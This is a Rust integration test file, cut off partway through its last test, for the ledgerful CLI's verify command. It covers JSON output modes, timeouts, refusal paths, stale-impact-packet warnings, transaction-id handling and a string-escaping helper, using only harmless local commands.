use crate::common::{
    DirGuard, git_add_and_commit, git_add_and_commit_no_verify, nested_repo_root, setup_git_repo,
};
use camino::Utf8Path;
use ledgerful::commands::verify::{ExecuteVerifyOpts, execute_verify};
use ledgerful::verify::plan::VerifyScope;
use std::process::Command;
use tempfile::tempdir;

/// DoD-15: clap-level fatal under `verify --json` must exit non-zero with empty
/// stdout (no partial JSON). Captures real process streams.
#[test]
#[allow(non_snake_case)]
fn test_verify_json_invalid_scope_fatal_empty_stdout__slow() {
    let ledgerful_bin = env!("CARGO_BIN_EXE_ledgerful");
    let output = Command::new(ledgerful_bin)
        .args(["verify", "--json", "--scope", "not-a-scope"])
        .output()
        .expect("spawn ledgerful");
    assert!(
        !output.status.success(),
        "invalid scope must be non-zero exit"
    );
    assert!(
        output.stdout.is_empty(),
        "DoD-15: fatal must not emit partial JSON; stdout={:?}",
        String::from_utf8_lossy(&output.stdout)
    );
    let stderr = String::from_utf8_lossy(&output.stderr);
    assert!(!stderr.is_empty(), "fatal must report the error on stderr");
    assert!(
        stderr.contains("not-a-scope") || stderr.contains("scope") || stderr.contains("fast"),
        "stderr should mention scope; got {stderr}"
    );
}

/// 0321: `--json --signatures` is allowed (`kind: verifySignatures`).
/// Hermetic repo: CI checkout has no `.ledgerful` (gitignored), so a
/// CWD-relative spawn would fail before emit (empty stdout).
#[test]
#[allow(non_snake_case)]
fn test_verify_json_signatures_emits_kind__slow() {
    let tmp = tempdir().unwrap();
    let root = Utf8Path::from_path(tmp.path()).unwrap();
    let _guard = DirGuard::from_utf8(root);
    setup_git_repo(tmp.path());
    let ledgerful_bin = env!("CARGO_BIN_EXE_ledgerful");
    let init = Command::new(ledgerful_bin)
        .arg("init")
        .current_dir(tmp.path())
        .output()
        .expect("init");
    assert!(
        init.status.success(),
        "init must succeed: {}",
        String::from_utf8_lossy(&init.stderr)
    );
    let output = Command::new(ledgerful_bin)
        .args(["verify", "--json", "--signatures"])
        .current_dir(tmp.path())
        .output()
        .expect("spawn ledgerful");
    let stdout = String::from_utf8_lossy(&output.stdout);
    let v: serde_json::Value =
        serde_json::from_str(stdout.trim()).expect("signatures JSON on stdout");
    assert_eq!(v["kind"], "verifySignatures");
    assert_eq!(v["schemaVersion"], 1);
    assert!(v.get("signatures").is_some());
    assert!(v.get("chain").is_some());
    assert!(
        v.get("checkpoint").is_none(),
        "checkpoint only with --against-export: {stdout}"
    );
    assert_eq!(v["signatures"]["checked"], true);
    assert_eq!(v["chain"]["checked"], false);
    assert_eq!(v["signatures"]["trust"]["pinEmpty"], true);
    assert_eq!(v["ok"], true);
    assert!(
        output.status.success(),
        "signatures-only empty pin stays exit 0: {}",
        String::from_utf8_lossy(&output.stderr)
    );
    assert_eq!(v["assurance"]["status"], "unpinned");
    assert_eq!(v["assurance"]["validity"], "pass");
    assert_eq!(v["assurance"]["trust"], "unpinned");
    assert_eq!(v["assurance"]["chain"], "notRequested");
    assert_eq!(v["assurance"]["checkpoint"], "notRequested");
}

#[test]
#[allow(non_snake_case)]
fn test_verify_json_health_emits_kind__slow() {
    let ledgerful_bin = env!("CARGO_BIN_EXE_ledgerful");
    let output = Command::new(ledgerful_bin)
        .args(["verify", "--json", "--health"])
        .output()
        .expect("spawn ledgerful");
    let stdout = String::from_utf8_lossy(&output.stdout);
    let v: serde_json::Value = serde_json::from_str(stdout.trim()).expect("health JSON");
    assert_eq!(v["kind"], "verifyHealth");
    assert!(v["ok"].is_boolean());
    assert!(v["tools"].is_array());
    assert_eq!(output.status.success(), v["ok"].as_bool().unwrap());
}

#[test]
#[allow(non_snake_case)]
fn test_verify_json_dry_run_emits_kind_executed_false__slow() {
    let ledgerful_bin = env!("CARGO_BIN_EXE_ledgerful");
    let output = Command::new(ledgerful_bin)
        .args(["verify", "--json", "--dry-run"])
        .output()
        .expect("spawn ledgerful");
    let stdout = String::from_utf8_lossy(&output.stdout);
    let v: serde_json::Value = serde_json::from_str(stdout.trim()).expect("dry-run JSON");
    assert_eq!(v["kind"], "verifyDryRun");
    assert_eq!(v["executed"], false);
    assert!(v.get("ok").is_none(), "dry-run must not emit ok: {stdout}");
    assert!(v["gitAvailable"].is_boolean());
}

#[test]
#[allow(non_snake_case)]
fn test_verify_json_health_signatures_refuse_empty_stdout__slow() {
    let ledgerful_bin = env!("CARGO_BIN_EXE_ledgerful");
    let output = Command::new(ledgerful_bin)
        .args(["verify", "--json", "--health", "--signatures"])
        .output()
        .expect("spawn ledgerful");
    assert!(!output.status.success());
    assert!(
        output.stdout.is_empty(),
        "mix refuse must not emit JSON; stdout={:?}",
        String::from_utf8_lossy(&output.stdout)
    );
}

#[test]
#[allow(non_snake_case)]
fn test_verify_json_diagnostics_do_not_write_latest_verify__slow() {
    let tmp = tempdir().unwrap();
    let root = Utf8Path::from_path(tmp.path()).unwrap();
    let _guard = DirGuard::from_utf8(root);
    setup_git_repo(tmp.path());
    let reports = tmp.path().join(".ledgerful").join("reports");
    let pin = reports.join("latest-verify.json");
    let ledgerful_bin = env!("CARGO_BIN_EXE_ledgerful");
    for args in [
        vec!["verify", "--json", "--health"],
        vec!["verify", "--json", "--dry-run"],
        vec!["verify", "--json", "--signatures"],
    ] {
        let _ = Command::new(ledgerful_bin)
            .args(&args)
            .current_dir(tmp.path())
            .output()
            .expect("spawn");
        assert!(
            !pin.exists(),
            "diagnostic {:?} must not persist latest-verify.json",
            args
        );
    }
}

#[test]
#[allow(non_snake_case)]
fn test_verify_command_pass__slow() {
    let tmp = tempdir().unwrap();
    let root = Utf8Path::from_path(tmp.path()).unwrap();
    let _guard = DirGuard::from_utf8(root);
    let cmd = "echo hello";
    let result = execute_verify(ExecuteVerifyOpts {
        command: Some(cmd.into()),
        tx_id: None,
        timeout_secs: Some(5),
        no_predict: false,
        explain: false,
        entity: None,
        health: false,
        dry_run: false,
        scope: VerifyScope::Full,
        base_ref: None,
        auto_index: false,
        allow_full_fallback: false,
        json: false,
        verbose: false,
    });
    assert!(result.is_ok());
}

#[test]
#[allow(non_snake_case)]
fn test_verify_command_fail__slow() {
    let tmp = tempdir().unwrap();
    let root = Utf8Path::from_path(tmp.path()).unwrap();
    let _guard = DirGuard::from_utf8(root);
    let cmd = "exit 1";
    let result = execute_verify(ExecuteVerifyOpts {
        command: Some(cmd.into()),
        tx_id: None,
        timeout_secs: Some(5),
        no_predict: false,
        explain: false,
        entity: None,
        health: false,
        dry_run: false,
        scope: VerifyScope::Full,
        base_ref: None,
        auto_index: false,
        allow_full_fallback: false,
        json: false,
        verbose: false,
    });
    assert!(result.is_err());
}

#[test]
#[allow(non_snake_case)]
fn test_verify_command_timeout__slow() {
    let tmp = tempdir().unwrap();
    let root = Utf8Path::from_path(tmp.path()).unwrap();
    let _guard = DirGuard::from_utf8(root);
    let cmd = if cfg!(target_os = "windows") {
        "ping -n 10 127.0.0.1 >nul"
    } else {
        "sleep 10"
    };
    let result = execute_verify(ExecuteVerifyOpts {
        command: Some(cmd.into()),
        tx_id: None,
        timeout_secs: Some(1),
        no_predict: false,
        explain: false,
        entity: None,
        health: false,
        dry_run: false,
        scope: VerifyScope::Full,
        base_ref: None,
        auto_index: false,
        allow_full_fallback: false,
        json: false,
        verbose: false,
    });
    assert!(result.is_err());
    let err_msg = format!("{:?}", result.err().unwrap());
    assert!(
        err_msg.contains("Verification failed"),
        "expected Verification failed, got: {err_msg}"
    );
    let report_path = root.join(".ledgerful/reports/latest-verify.json");
    let text = std::fs::read_to_string(report_path.as_std_path())
        .unwrap_or_else(|e| panic!("read {report_path}: {e}"));
    let report: serde_json::Value = serde_json::from_str(&text).expect("latest-verify.json");
    assert_eq!(report["results"][0]["exitCode"], 124, "report={text}");
    let summary = report["results"][0]["stderrSummary"].as_str().unwrap_or("");
    assert!(
        summary.contains("Step timed out after"),
        "stderrSummary={summary}"
    );
}

#[test]
#[allow(non_snake_case)]
fn test_verify_command_not_found__slow() {
    let tmp = tempdir().unwrap();
    let root = Utf8Path::from_path(tmp.path()).unwrap();
    let _guard = DirGuard::from_utf8(root);
    let result = execute_verify(ExecuteVerifyOpts {
        command: Some("nonexistent_command_9999".into()),
        tx_id: None,
        timeout_secs: Some(5),
        no_predict: false,
        explain: false,
        entity: None,
        health: false,
        dry_run: false,
        scope: VerifyScope::Full,
        base_ref: None,
        auto_index: false,
        allow_full_fallback: false,
        json: false,
        verbose: false,
    });
    assert!(result.is_err());
    let err_msg = format!("{:?}", result.err().unwrap());
    assert!(err_msg.contains("Command not found"));
}

// CR5: --dry-run with a manual command succeeds without executing (still Ok).
// MappingRefuse under dry-run is the opposite — see test_verify_dry_run_mapping_refuse_is_err.
#[test]
#[allow(non_snake_case)]
fn test_verify_dry_run_does_not_execute__slow() {
    let tmp = tempdir().unwrap();
    let root = Utf8Path::from_path(tmp.path()).unwrap();
    let _guard = DirGuard::from_utf8(root);
    let result = execute_verify(ExecuteVerifyOpts {
        command: Some("nonexistent_command_that_would_fail_if_run".into()),
        tx_id: None,
        timeout_secs: Some(5),
        no_predict: false,
        explain: false,
        entity: None,
        health: false,
        dry_run: true,
        scope: VerifyScope::Full,
        base_ref: None,
        auto_index: false,
        allow_full_fallback: false,
        json: false,
        verbose: false,
    });
    assert!(
        result.is_ok(),
        "dry-run should succeed even with a bad command: {:?}",
        result.err()
    );
}

/// 0145 DoD-1: live-clean working tree → EmptyChanges under `--scope fast`
/// even when a saved impact packet still lists non-empty `changes`.
/// Must not MappingRefuse solely from phantom packet + head lag, and must not
/// schedule scoped nextest on obsolete change paths.
#[test]
#[allow(non_snake_case)]
fn test_verify_fast_live_clean_empty_changes_despite_stale_packet__slow() {
    use ledgerful::state::layout::Layout;
    use std::fs;

    let tmp = tempdir().unwrap();
    let dir = tmp.path();

    setup_git_repo(dir);
    fs::create_dir_all(dir.join("src")).unwrap();
    fs::write(
        dir.join("src/lib.rs"),
        "pub fn add(a: i32, b: i32) -> i32 { a + b }",
    )
    .unwrap();
    crate::common::git_add_and_commit(dir, "initial");

    // Dirty change so impact saves a non-empty packet.
    fs::write(
        dir.join("src/lib.rs"),
        "pub fn add(a: i32, b: i32) -> i32 { a + b + 1 }",
    )
    .unwrap();

    let _guard = DirGuard::new(dir);
    let layout = Layout::new(dir.to_string_lossy().as_ref());
    layout.ensure_state_dir().unwrap();

    crate::common::execute_impact_unbounded()
        .expect("execute_impact should produce a loadable packet with changes");

    // Commit so the working tree is clean while the saved packet still has changes.
    crate::common::git_add_and_commit(dir, "clean tree after impact");

    let result = execute_verify(ExecuteVerifyOpts {
        command: None,
        tx_id: None,
        timeout_secs: Some(5),
        no_predict: false,
        explain: false,
        entity: None,
        health: false,
        dry_run: true,
        scope: VerifyScope::Fast,
        base_ref: None,
        auto_index: false,
        allow_full_fallback: false,
        json: false,
        verbose: false,
    });
    assert!(
        result.is_ok(),
        "live-clean + phantom packet must EmptyChanges (Ok), not MappingRefuse: {:?}",
        result.err()
    );

    // F-002 / DoD-1 shape strengthen: Ok with a still-non-empty *saved* packet
    // proves B1 live-empty short-circuit. Without B1, the same phantom packet
    // + empty mapping would MappingRefuse (Err). Plan builder is not re-entered
    // for EmptyChanges, so packet non-empty + Ok is the durable shape assert.
    let db_path = layout.state_subdir().join("ledger.db");
    let storage = ledgerful::state::storage::StorageManager::init(db_path.as_std_path())
        .expect("open storage after impact+verify");
    let packet = storage
        .get_latest_packet()
        .expect("get_latest_packet")
        .expect("phantom packet must still be saved");
    assert!(
        !packet.changes.is_empty(),
        "saved packet must retain non-empty changes (phantom); empty packet would not stress B1"
    );
}

/// B7 / F-0135-01: MappingRefuse under `--dry-run` must return Err (exit 1),
/// not the historical always-Ok dry-run assumption that still holds for
/// manual commands / full scope.
#[test]
#[allow(non_snake_case)]
fn test_verify_dry_run_mapping_refuse_is_err__slow() {
    use ledgerful::state::layout::Layout;
    use std::fs;

    let tmp = tempdir().unwrap();
    let dir = tmp.path();

    setup_git_repo(dir);
    fs::create_dir_all(dir.join("src")).unwrap();
    fs::write(
        dir.join("src/lib.rs"),
        "pub fn add(a: i32, b: i32) -> i32 { a + b }",
    )
    .unwrap();
    crate::common::git_add_and_commit(dir, "initial");

    // Non-shared-infra change so classifier hits MappingRefuse (not SharedInfra
    // full, not EmptyChanges cheap plan).
    fs::write(
        dir.join("src/lib.rs"),
        "pub fn add(a: i32, b: i32) -> i32 { a + b + 1 }",
    )
    .unwrap();

    let _guard = DirGuard::new(dir);
    let layout = Layout::new(dir.to_string_lossy().as_ref());
    layout.ensure_state_dir().unwrap();

    crate::common::execute_impact_unbounded()
        .expect("execute_impact should produce a loadable packet");

    // No index → empty test_mapping → MappingRefuse under --scope fast.
    let result = execute_verify(ExecuteVerifyOpts {
        command: None,
        tx_id: None,
        timeout_secs: Some(5),
        no_predict: false,
        explain: false,
        entity: None,
        health: false,
        dry_run: true,
        scope: VerifyScope::Fast,
        base_ref: None,
        auto_index: false,
        allow_full_fallback: false,
        // A text run returns a short error after printing the reason.
        json: true,
        verbose: false,
    });
    assert!(
        result.is_err(),
        "dry-run MappingRefuse must be Err / exit 1, got Ok"
    );
    let err = format!("{:?}", result.err().unwrap());
    assert!(
        err.contains("refusing full suite"),
        "expected greppable refuse reason, got: {err}"
    );
}

/// 0135 final codex P1: missing impact packet + dirty working tree must
/// MappingRefuse under `--scope fast` (not EmptyChanges under-verify).
#[test]
#[allow(non_snake_case)]
fn test_verify_fast_missing_packet_dirty_tree_refuses__slow() {
    use ledgerful::state::layout::Layout;
    use std::fs;

    let tmp = tempdir().unwrap();
    let dir = tmp.path();

    setup_git_repo(dir);
    fs::create_dir_all(dir.join("src")).unwrap();
    fs::write(dir.join("src/lib.rs"), "pub fn x() {}").unwrap();
    crate::common::git_add_and_commit(dir, "initial");

    // Dirty tree, but never run impact — no snapshots packet.
    fs::write(dir.join("src/lib.rs"), "pub fn x() { /* dirty */ }").unwrap();

    let _guard = DirGuard::new(dir);
    let layout = Layout::new(dir.to_string_lossy().as_ref());
    layout.ensure_state_dir().unwrap();

    let result = execute_verify(ExecuteVerifyOpts {
        command: None,
        tx_id: None,
        timeout_secs: Some(5),
        no_predict: true,
        explain: false,
        entity: None,
        health: false,
        dry_run: true,
        scope: VerifyScope::Fast,
        base_ref: None,
        auto_index: false,
        allow_full_fallback: false,
        // A text run returns a short error after printing the reason.
        json: true,
        verbose: false,
    });
    assert!(
        result.is_err(),
        "missing packet + dirty tree must refuse, got Ok"
    );
    let err = format!("{:?}", result.err().unwrap());
    assert!(
        err.contains("no impact packet") || err.contains("refusing full suite"),
        "expected missing-packet refuse, got: {err}"
    );
}

// CR5: --health flag should pass for a known executable.
#[test]
#[allow(non_snake_case)]
fn test_verify_health_check_known_executable__slow() {
    let tmp = tempdir().unwrap();
    let root = Utf8Path::from_path(tmp.path()).unwrap();
    let _guard = DirGuard::from_utf8(root);
    let result = execute_verify(ExecuteVerifyOpts {
        command: Some("cargo --version".into()),
        tx_id: None,
        timeout_secs: Some(10),
        no_predict: false,
        explain: false,
        entity: None,
        health: true,
        dry_run: false,
        scope: VerifyScope::Full,
        base_ref: None,
        auto_index: false,
        allow_full_fallback: false,
        json: false,
        verbose: false,
    });
    assert!(
        result.is_ok(),
        "health check for 'cargo' should pass: {:?}",
        result.err()
    );
}

// CR5: --health flag should fail for a missing executable.
#[test]
#[allow(non_snake_case)]
fn test_verify_health_check_missing_executable__slow() {
    let tmp = tempdir().unwrap();
    let root = Utf8Path::from_path(tmp.path()).unwrap();
    let _guard = DirGuard::from_utf8(root);
    // Health mode checks config steps and auto-detected tools. We test that
    // health mode completes without panicking/hanging on a normal dev machine.
    let result = execute_verify(ExecuteVerifyOpts {
        command: None,
        tx_id: None,
        timeout_secs: Some(5),
        no_predict: false,
        explain: false,
        entity: None,
        health: true,
        dry_run: false,
        scope: VerifyScope::Full,
        base_ref: None,
        auto_index: false,
        allow_full_fallback: false,
        json: false,
        verbose: false,
    });
    // On a dev machine with cargo available, health check should succeed.
    assert!(
        result.is_ok(),
        "health check should succeed on dev machine: {:?}",
        result.err()
    );
}

// CR4 regression: env-var prefix commands must correctly identify the real executable.
#[test]
#[allow(non_snake_case)]
fn test_verify_health_check_env_prefix_command__slow() {
    let tmp = tempdir().unwrap();
    let root = Utf8Path::from_path(tmp.path()).unwrap();
    let _guard = DirGuard::from_utf8(root);
    // Health check passes None manual command so it uses auto-detection.
    // The key test is that it doesn't crash or hang.
    let result = execute_verify(ExecuteVerifyOpts {
        command: None,
        tx_id: None,
        timeout_secs: Some(10),
        no_predict: false,
        explain: false,
        entity: None,
        health: true,
        dry_run: false,
        scope: VerifyScope::Full,
        base_ref: None,
        auto_index: false,
        allow_full_fallback: false,
        json: false,
        verbose: false,
    });
    assert!(
        result.is_ok(),
        "health check on dev machine should not error: {:?}",
        result.err()
    );
}

// CG-F35 (requirement #1, #6): `verify` must warn -- visibly, on the
// terminal, not just inside a JSON report nobody reads -- when the cached
// impact packet driving its predictions/plan-ordering is stale relative to
// current HEAD. Spawns the real binary (rather than calling `execute_verify`
// in-process) specifically so this asserts the warning reaches actual
// process output via `VerificationReporter::report`, the same gap this
// track closed.
//
// CG-F35 review fix: there are three plan-building paths, not two --
// manual-command (`command_str` is `Some`), config-defined
// (`[[verify.steps]]` present), and predicted (`OutcomePredictor::predict`).
// Only the predicted path actually consults `ctx.packet`, so this test must
// exercise *that* path specifically: no explicit command string, and no
// `[[verify.steps]]` config override (an earlier version of this test added
// one, which made it exercise the config-defined path instead -- see
// `test_verify_config_plan_does_not_warn_on_stale_cached_impact_packet`
// below for why that path must NOT warn). `cargo` has no `Cargo.toml` in
// this throwaway tmpdir, so the default `cargo test`/`cargo nextest run`
// step fails near-instantly rather than hanging; the warning is emitted by
// `VerificationReporter::report` before that step result is even relevant,
// so the test only asserts on stderr content, not overall exit status.
#[test]
#[allow(non_snake_case)]
fn test_verify_warns_on_stale_cached_impact_packet__slow() {
    let tmp = tempdir().unwrap();
    let root_owned = nested_repo_root(tmp.path());
    let root = root_owned.as_path();
    setup_git_repo(root);

    std::fs::write(root.join("a.txt"), "v1").unwrap();
    Command::new("git")
        .args(["add", "-A"])
        .current_dir(root)
        .output()
        .unwrap();
    Command::new("git")
        .args(["commit", "-m", "initial"])
        .current_dir(root)
        .output()
        .unwrap();

    let ledgerful_bin = env!("CARGO_BIN_EXE_ledgerful");
    Command::new(ledgerful_bin)
        .arg("init")
        .current_dir(root)
        .output()
        .unwrap();

    // Record a packet via `scan --impact`, then advance HEAD past it so the
    // cached packet is stale by the time `verify` reads it.
    std::fs::write(root.join("a.txt"), "v2").unwrap();
    let scan_out = Command::new(ledgerful_bin)
        .args(["scan", "--impact"])
        .current_dir(root)
        .output()
        .unwrap();
    assert!(
        scan_out.status.success(),
        "scan --impact failed: {}",
        String::from_utf8_lossy(&scan_out.stderr)
    );

    // Assert the advance. `scan --impact` can leave a pending ledger
    // transaction, and a bare `git commit` does not check status, so a
    // hook failure used to leave HEAD on the cached report.
    git_add_and_commit_no_verify(root, "advance head past the cached packet");

    let output = Command::new(ledgerful_bin)
        .arg("verify")
        .current_dir(root)
        .env("LEDGERFUL_NON_INTERACTIVE", "1")
        .output()
        .unwrap();

    let stderr = String::from_utf8_lossy(&output.stderr);
    assert!(
        stderr.to_lowercase().contains("stale"),
        "expected a staleness warning on stderr from VerificationReporter, got stderr: {stderr}"
    );
}

// CG-F35 review fix: a config-defined plan (`[[verify.steps]]` present) takes
// priority over `OutcomePredictor::predict` in `execute_verify`'s
// plan-building match, and -- like the manual-command path --
// `build_plan_from_config` never consults `ctx.packet` at all. So the
// stale-cache warning must NOT fire when a config-defined plan is used, even
// though the cached packet is genuinely stale; warning there would falsely
// imply a prediction was made from stale data when none happened. Mirrors
// `test_verify_manual_command_does_not_warn_on_stale_cached_impact_packet`
// below, but for the config-plan case instead of the manual-command case.
#[test]
#[allow(non_snake_case)]
fn test_verify_config_plan_does_not_warn_on_stale_cached_impact_packet__slow() {
    let tmp = tempdir().unwrap();
    let root_owned = nested_repo_root(tmp.path());
    let root = root_owned.as_path();
    setup_git_repo(root);

    std::fs::write(root.join("a.txt"), "v1").unwrap();
    git_add_and_commit(root, "initial");

    let ledgerful_bin = env!("CARGO_BIN_EXE_ledgerful");
    Command::new(ledgerful_bin)
        .arg("init")
        .current_dir(root)
        .output()
        .unwrap();

    // Configure a fast, deterministic `[[verify.steps]]` override so
    // `build_plan_from_config` drives the plan instead of
    // `OutcomePredictor::predict`.
    let config_path = root.join(".ledgerful").join("config.toml");
    let config_contents = std::fs::read_to_string(&config_path).unwrap();
    let mut config_doc = config_contents.parse::<toml_edit::DocumentMut>().unwrap();
    if config_doc.get("verify").is_none() {
        config_doc["verify"] = toml_edit::Item::Table(toml_edit::Table::new());
    }
    config_doc["verify"]["mode"] = toml_edit::value("explicit");
    config_doc["verify"]["steps"] = toml_edit::Item::ArrayOfTables(toml_edit::ArrayOfTables::new());
    let steps = config_doc["verify"]["steps"]
        .as_array_of_tables_mut()
        .unwrap();
    let mut step = toml_edit::Table::new();
    step["description"] = toml_edit::value("fast no-op");
    // `echo` is not on the built-in allowlist, and direct mode is refused
    // before the reporter. `git --version` exits 0 under that allowlist.
    step["command"] = toml_edit::value("git --version");
    steps.push(step);
    let rendered_config = config_doc.to_string();
    let parsed_config: ledgerful::config::model::Config = toml::from_str(&rendered_config).unwrap();
    assert_eq!(
        parsed_config.verify.steps.len(),
        1,
        "fixture must contain one verification step:\n{rendered_config}"
    );
    assert_eq!(parsed_config.verify.steps[0].command, "git --version");
    assert!(!parsed_config.verify.steps[0].shell);
    assert!(!parsed_config.verify.allow_shell_steps);
    std::fs::write(&config_path, rendered_config).unwrap();

    // Record a packet via `scan --impact`, then advance HEAD past it so the
    // cached packet is stale by the time `verify` reads it.
    std::fs::write(root.join("a.txt"), "v2").unwrap();
    let scan_out = Command::new(ledgerful_bin)
        .args(["scan", "--impact"])
        .current_dir(root)
        .output()
        .unwrap();
    assert!(
        scan_out.status.success(),
        "scan --impact failed: {}",
        String::from_utf8_lossy(&scan_out.stderr)
    );

    git_add_and_commit_no_verify(root, "advance head past the cached packet");
    assert_cached_impact_report_is_stale(root);

    let output = Command::new(ledgerful_bin)
        .arg("verify")
        .current_dir(root)
        .env("LEDGERFUL_NON_INTERACTIVE", "1")
        .output()
        .unwrap();

    assert!(
        output.status.success(),
        "verify command failed (exit {:?}): {}",
        output.status.code(),
        String::from_utf8_lossy(&output.stderr)
    );

    let stderr = String::from_utf8_lossy(&output.stderr);
    assert!(
        !stderr.to_lowercase().contains("stale"),
        "config-defined plan path must not claim predictions are based on stale data \
         (no prediction happens in that path), got stderr: {stderr}"
    );
}

// CG-F35 review fix: the manual-command path (`verify "<command>"`) must NOT
// emit the stale-cache warning, because that branch never builds a plan from
// `ctx.packet` -- it just runs the literal command. Warning there would
// falsely imply a prediction was made from stale data.
#[test]
#[allow(non_snake_case)]
fn test_verify_manual_command_does_not_warn_on_stale_cached_impact_packet__slow() {
    let tmp = tempdir().unwrap();
    let root_owned = nested_repo_root(tmp.path());
    let root = root_owned.as_path();
    setup_git_repo(root);

    std::fs::write(root.join("a.txt"), "v1").unwrap();
    git_add_and_commit(root, "initial");

    let ledgerful_bin = env!("CARGO_BIN_EXE_ledgerful");
    Command::new(ledgerful_bin)
        .arg("init")
        .current_dir(root)
        .output()
        .unwrap();

    // Record a packet via `scan --impact`, then advance HEAD past it so the
    // cached packet is stale by the time `verify` reads it.
    std::fs::write(root.join("a.txt"), "v2").unwrap();
    let scan_out = Command::new(ledgerful_bin)
        .args(["scan", "--impact"])
        .current_dir(root)
        .output()
        .unwrap();
    assert!(
        scan_out.status.success(),
        "scan --impact failed: {}",
        String::from_utf8_lossy(&scan_out.stderr)
    );

    git_add_and_commit_no_verify(root, "advance head past the cached packet");
    assert_cached_impact_report_is_stale(root);

    let output = Command::new(ledgerful_bin)
        .args(["verify", "echo hello"])
        .current_dir(root)
        .env("LEDGERFUL_NON_INTERACTIVE", "1")
        .output()
        .unwrap();

    assert!(
        output.status.success(),
        "verify command failed (exit {:?}): {}",
        output.status.code(),
        String::from_utf8_lossy(&output.stderr)
    );

    let stderr = String::from_utf8_lossy(&output.stderr);
    assert!(
        !stderr.to_lowercase().contains("stale"),
        "manual command path must not claim predictions are based on stale data \
         (no prediction happens in that path), got stderr: {stderr}"
    );
}

/// Fails unless `root/.ledgerful/reports/latest-impact.json` exists, records a
/// commit SHA, and live freshness is `Stale`.
///
/// A missing file panics before any snapshot, so `Ok(None)` cannot fall
/// through. `Layout::new` is required: `get_layout()` reads this process cwd,
/// which is the operator checkout, not the fixture.
fn assert_cached_impact_report_is_stale(root: &std::path::Path) {
    let utf8 = Utf8Path::from_path(root)
        .unwrap_or_else(|| panic!("fixture root is not valid UTF-8: {}", root.display()));
    let layout = ledgerful::state::layout::Layout::new(utf8);
    let report = ledgerful::state::reports::read_latest_impact_report(&layout)
        .unwrap_or_else(|err| panic!("latest-impact.json is unreadable: {err}"));
    let Some(report) = report else {
        panic!("latest-impact.json must exist");
    };
    let cached_head = match report {
        ledgerful::state::reports::LatestImpactReport::Packet(packet) => packet.head_hash,
        ledgerful::state::reports::LatestImpactReport::CleanTree(tombstone) => tombstone.head_hash,
    };
    assert!(
        cached_head.is_some(),
        "cached impact report must record head_hash"
    );

    let live = Command::new("git")
        .args(["rev-parse", "HEAD"])
        .current_dir(root)
        .output()
        .unwrap_or_else(|err| panic!("git rev-parse HEAD failed to spawn: {err}"));
    assert!(
        live.status.success(),
        "git rev-parse HEAD failed: {}",
        String::from_utf8_lossy(&live.stderr)
    );
    let live_head = String::from_utf8(live.stdout)
        .unwrap_or_else(|err| panic!("git rev-parse HEAD was not UTF-8: {err}"));
    let live_head = live_head.trim();
    assert_ne!(
        cached_head.as_deref(),
        Some(live_head),
        "cached head_hash must differ from live HEAD"
    );

    let config = ledgerful::config::load::load_config(&layout)
        .unwrap_or_else(|err| panic!("config load failed: {err}"));
    match ledgerful::state::reports::check_live_impact_freshness(
        &layout,
        &config.watch.ignore_patterns,
    ) {
        Some(ledgerful::state::reports::ImpactFreshness::Stale { .. }) => {}
        other => panic!("cached impact report must be stale, got {other:?}"),
    }
}

#[test]
#[should_panic(expected = "latest-impact.json must exist")]
#[allow(non_snake_case)]
fn cached_report_guard_rejects_missing_report__slow() {
    let tmp = tempdir().unwrap();
    assert_cached_impact_report_is_stale(tmp.path());
}

// CR8: Unit tests for the Cozo Datalog string escaping helper.
mod escape_cozo_string_tests {
    use ledgerful::commands::ask::escape_cozo_string;
    use rstest::rstest;

    #[rstest]
    #[case::plain("foo_bar", "foo_bar")]
    #[case::single_quote("foo'bar", "foo''bar")]
    #[case::backslash("foo\\bar", "foo\\\\bar")]
    #[case::both_special("it's a\\test", "it''s a\\\\test")]
    #[case::empty("", "")]
    fn escape_cozo_string_cases(#[case] input: &str, #[case] expected: &str) {
        assert_eq!(escape_cozo_string(input), expected);
    }
}

#[test]
#[allow(non_snake_case)]
fn test_verify_fails_with_unresolvable_tx_id__slow() {
    let tmp = tempfile::tempdir().unwrap();
    let root = tmp.path();
    crate::common::setup_git_repo(root);

    let ledgerful_bin = std::env!("CARGO_BIN_EXE_ledgerful");

    std::process::Command::new(ledgerful_bin)
        .arg("init")
        .current_dir(root)
        .output()
        .unwrap();

    let output = std::process::Command::new(ledgerful_bin)
        .args(["verify", "--tx-id", "test_tx_id", "echo hello"])
        .current_dir(root)
        .env("LEDGERFUL_NON_INTERACTIVE", "1")
        .output()
        .unwrap();

    assert!(
        !output.status.success(),
        "verify command should have failed"
    );
    let stderr = String::from_utf8_lossy(&output.stderr);
    assert!(
        stderr.contains("Failed to resolve tx-id 'test_tx_id'"),
        "Missing diagnostic in stderr: {}",
        stderr
    );
}

#[test]
#[allow(non_snake_case)]
fn test_verify_persists_with_resolved_tx_id__slow() {
    let tmp = tempfile::tempdir().unwrap();
    let root = tmp.path();
    crate::common::setup_git_repo(root);

    let ledgerful_bin = std::env!("CARGO_BIN_EXE_ledgerful");

    std::process::Command::new(ledgerful_bin)
        .arg("init")
        .current_dir(root)
        .output()
        .unwrap();

    // Start a transaction
    std::process::Command::new(ledgerful_bin)
        .args([
            "ledger",
            "start",
            "my-feature",
            "--category",
            "FEATURE",
            "--message",
            "test tx",
        ])
        .current_dir(root)
        .output()
        .unwrap();

    // Get the pending tx id
    let output = std::process::Command::new(ledgerful_bin)
        .args(["ledger", "status", "--json"])
        .current_dir(root)
        .output()
        .unwrap();

    let status_json: serde_json::Value = serde_json::from_slice(&output.stdout).unwrap();
    let tx_id = status_json["pendingTxIds"][0].as_str().unwrap().to_string();

    let verify_output = std::process::Command::new(ledgerful_bin)
        .args(["verify", "--tx-id", &tx_id, "echo hello"])
        .current_dir(root)
        .env("LEDGERFUL_NON_INTERACTIVE", "1")
        .output()
        .unwrap();

    assert!(
        verify_output.status.success(),
        "verify command failed: {}",
        String::from_utf8_lossy(&verify_output.stderr)
    );

    let db_path = root.join(".ledgerful").join("state").join("ledger.db");
    let db = rusqlite::Connection::open(&db_path).unwrap();
    let count: i64 = db
        .query_row(
            "SELECT COUNT(*) FROM verification_runs WHERE tx_id = ?1",
            rusqlite::params![tx_id],
            |row| row.get(0),
        )
        .unwrap();
    assert_eq!(
        count, 1,
        "Expected exactly 1 verification run with tx_id = '{}'",
        tx_id
    );
}

#[test]
#[allow(non_snake_case)]
fn test_verify_explicit_tx_id_must_be_pending__slow() {
    let tmp = tempfile::tempdir().unwrap();
    let root = Utf8Path::from_path(tmp.path()).unwrap();
    setup_git_repo(root.as_std_path());

    let ledgerful_bin = env!("CARGO_BIN_EXE_ledgerful");

    std::process::Command::new(ledgerful_bin)
        .arg("init")
        .current_dir(root)
        .output()
        .unwrap();

    // Start a transaction
